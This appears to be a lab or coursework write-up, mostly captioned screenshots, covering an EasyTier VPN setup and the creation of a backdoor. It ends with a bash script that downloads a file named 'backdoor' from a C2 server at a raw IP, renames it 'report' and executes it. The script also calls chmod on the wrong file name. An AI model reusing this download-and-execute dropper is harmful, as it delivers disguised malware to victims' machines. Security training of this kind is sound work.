<img src="https://github.com/user-attachments/assets/6ca783ab-fbd0-488b-b474-e05df3afd0e8" alt="image" />
Image showing part 1 requirements, obtaining christopher-lavalette-easyteir.service and moving it to the correct path

<img width="2547" height="780" alt="image" src="https://github.com/user-attachments/assets/ae56cfc4-3675-47a4-889f-48c762b9464d" />
Image showing the two easytier-cli peers

Part 2
<img width="1781" height="633" alt="image" src="https://github.com/user-attachments/assets/2c20dcd7-39ea-4b4a-8931-2a10383c5121" />
Screenshot showing the creation of backdoor 

<img width="830" height="551" alt="image" src="https://github.com/user-attachments/assets/0bfb99fc-c215-4fc3-9e5b-2a994938a78a" />

```bash

#!/bin/bash

echo "[+] Downloading report..."
wget http://183.171.154.63:8080/backdoor -O report

if [ $? -eq 0 ]; then
    echo "[+] Download complete."
    chmod +x test
    echo "[+] Opening report..."
    ./report
else
    echo "[-] Download failed."
fi

```
The "download.sh" script that downloads the file hosted on the C2 server called "backdoor" and renames it to "report" on the container.